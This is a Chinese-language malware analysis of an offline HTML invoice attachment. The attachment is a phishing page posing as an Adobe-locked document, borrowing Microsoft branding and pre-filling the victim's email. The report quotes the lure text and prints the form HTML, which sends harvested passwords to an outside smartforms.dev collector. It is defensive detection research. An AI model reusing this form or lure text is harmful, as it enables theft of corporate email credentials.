# [sample] 2026-07 离线 HTML 采购发票附件仿冒 Adobe Security 锁定文档诱导输入邮箱密码样本

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· 离线 HTML 邮件附件（Offline HTML Attachment）仿冒文档解锁与只读预填邮箱口令收割
* **活跃时间与地区**：2026-07-19 首次捕获（MalwareBazaar 在野样本）· 定向投递企业采购/财务邮箱（样本硬编码目标地址 `gri@irbre.com`），单样本纯文本 HTML 体积 134,961 字节
* **涉事软件与样本**：
  * 伪装品牌与界面：页面标题 `Adobe Security`，混用微软登录页图标（`logincdn.msauth.net/16.000.28799.4/images/favicon.ico`）与内嵌微软四色方块 SVG 徽标，诱饵文件名为 `Purchase_Order_Invoice_1025.html` 与 `Scanned Document02901.pdf`
  * 凭据回传接口：`https://smartforms.dev/submit/6a5ac8f0c184545ccc22c342`（表单 `POST` 提交）
  * 外链静态资源：`code.jquery.com/jquery-1.12.4.min.js`、`i.ibb.co/RZ844CK/n-FD0-VULvjbv.png`、`i.imgur.com/9nWspyv.png`
  * 样本 SHA-256：`8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/AdobePDF-HTMLPhish_8f04100e8545_8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/AdobePDF-HTMLPhish_8f04100e85450568.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：采购发票附件投递与本地浏览器打开

* **行为序列与强迫交互**：
  1. 攻击者以采购订单发票为主题投递名为 `Purchase_Order_Invoice_1025.html`（134,961 字节）的离线 HTML 邮件附件，规避外链 URL 黑名单网关检测。
  2. 受害者在本地双击或通过浏览器打开附件后，页面直接在本地渲染出完整内联的 Bootstrap v3.3.7 样式登录卡片，无需先跳转外部登录域即可呈现完整诱骗界面。
* **真实诱骗原话 / 界面文案**：原文未披露邮件正文话术，浏览器标签页标题如下：

> **【钓鱼页面标签页标题】**
> * `"Adobe Security"`（Adobe 安全验证）

#### 阶段 2：跨品牌视觉混用与只读预填邮箱锁定信任

* **行为序列与强迫交互**：
  1. 页面顶部 `<link rel="shortcut icon">` 引用微软登录 CDN 图标 `https://logincdn.msauth.net/16.000.28799.4/images/favicon.ico`，并在卡片顶部内嵌微软四色方块 SVG 标志与第三方图床图片（`i.imgur.com/9nWspyv.png`、`i.ibb.co/RZ844CK/n-FD0-VULvjbv.png`），同时内嵌 Base64 GIF 加载动画（`#loaderrr`）。
  2. 登录表单通过 `<input style="margin-top: 18px; border:none;" readonly name="email" value="gri@irbre.com">` 去除边框并将受害者企业邮箱设为只读，营造“系统已识别当前办公账号、仅需补充口令解锁文档”的既成事实感。
* **真实诱骗原话 / 界面文案**：

> **【只读预填账号与文档解锁诱导文案】**
> * `"gri@irbre.com"`（以无边框只读输入框形式预填展示受害者企业邮箱）
> * `"Enter password"`（输入密码）
> * `"This is a secured Document🔒. Login to Access Document!"`（这是一份受保护的文档🔒。请登录以访问文档！）

#### 阶段 3：以加密扫描件下载名义强迫输入邮箱口令

* **行为序列与强迫交互**：
  1. 密码框上方以蓝色提示语强调文档已加锁，密码框下方附带伪装 PDF 附件链接 `Scanned Document02901.pdf` 与蓝色 `Download` 提交按钮，底部仿冒微软页脚 `Privacy & cookies` 与 `Terms of use`。
  2. 若受害者未填写密码直接点击 `Download`，浏览器将触发前端 `oninvalid` 自定义校验提示，强迫输入非空口令后方允许提交。
* **真实诱骗原话 / 界面文案**：

> **【密码输入框、下载按钮与前端强迫校验提示】**
> * `"Password"`（密码——输入框占位文本）
> * `"Scanned Document02901.pdf"`（扫描文档02901.pdf——伪装附件链接文本）
> * `"Download"`（下载——表单提交按钮文案）
> * `"Password is Required"`（必须填写密码——空提交时触发的自定义校验提示）
> * `"Privacy & cookies"` / `"Terms of use"`（隐私与 Cookie / 使用条款——底部仿冒页脚文案）

![阶段 3 实景（本机实拍）：脱机打开样本后渲染的仿微软风格密码验证卡片，显示顶部破损外链图框、只读预填邮箱 gri@irbre.com、Enter password 标题、加密文档解锁提示、Scanned Document02901.pdf 链接、蓝色 Download 按钮及底部 Terms of use 与 Privacy & cookies 页脚](../../assets/samples/web/8f04100e8545_offline_browser.png)

#### 阶段 4：表单直传第三方表单托管平台收割凭据

* **行为序列与强迫交互**：
  1. 受害者输入企业邮箱密码并点击 `Download` 后，`<form id="pass-form2" method="post">` 将只读预填的 `email` 字段（`gri@irbre.com`）与受害者输入的 `password` 字段一并 `POST` 提交至第三方表单收集接口 `https://smartforms.dev/submit/6a5ac8f0c184545ccc22c342`，完成凭据窃取。
* **真实诱骗原话 / 界面文案**：本阶段为后台表单 `POST` 提交动作，界面无新增诱骗文本。

---

### 真实样本静态逆向与代码对抗特征

* **关键表单、只读邮箱预填与跨品牌资源混用源码**（摘自本地样本 `AdobePDF-HTMLPhish_8f04100e85450568.html`）：
  * 页面在 `<head>` 声明 `<title>Adobe Security</title>` 的同时引用微软登录 CDN 的 `favicon.ico` 并在正文内嵌微软四色方块 SVG；表单主体直接将 `smartforms.dev` 合法 SaaS 表单服务作为凭据接收端：

```html
<link rel="shortcut icon" id="favicon" href="https://logincdn.msauth.net/16.000.28799.4/images/favicon.ico">
<title>Adobe Security</title>
...
<div id="eee" class="">
    <form id="pass-form2" class="pass-form2" method="post" action="https://smartforms.dev/submit/6a5ac8f0c184545ccc22c342">
    <input style="margin-top: 18px; border:none;" readonly name="email" value="gri@irbre.com"></input>
    <h3 class="auth__title">Enter password</h3>
    <div style="color:#0067b8;">This is a secured Document🔒. Login to Access Document!</div>
    <br>
    <div class="form-group">
        <input type="password" required name="password" class="form-control custom-input has-error"
               placeholder="Password" aria-label="Password" autofocus="true"
               oninvalid="this.setCustomValidity('Password is Required')"
               oninput="this.setCustomValidity('')">
    </div>
    <div class="form-group" style="font-size: 13px; line-height: 20px;">
        <a href="">Scanned Document02901.pdf</a>
    </div>
    <div class="text-right">
        <button class="btn btn-primary btn-custom" type="submit" name="submit">Download</button>
    </div>
</form></div>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本档案基于本地捕获在野恶意样本静态逆向与脱机渲染取证撰写）。
* **真实下载样本**：
  * MalwareBazaar 在野样本池捕获实样 | SHA-256：`8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385`
  * 本地样本总库归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/AdobePDF-HTMLPhish_8f04100e8545_8f04100e8545056820957f9e010c3ffd83f248329cb369487e6d04f4a19c4385.zip`
  * 本地样本总库载荷：[AdobePDF-HTMLPhish_8f04100e85450568.html](file:///C:/my_huawei/端安全检测智能体/样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/AdobePDF-HTMLPhish_8f04100e85450568.html)
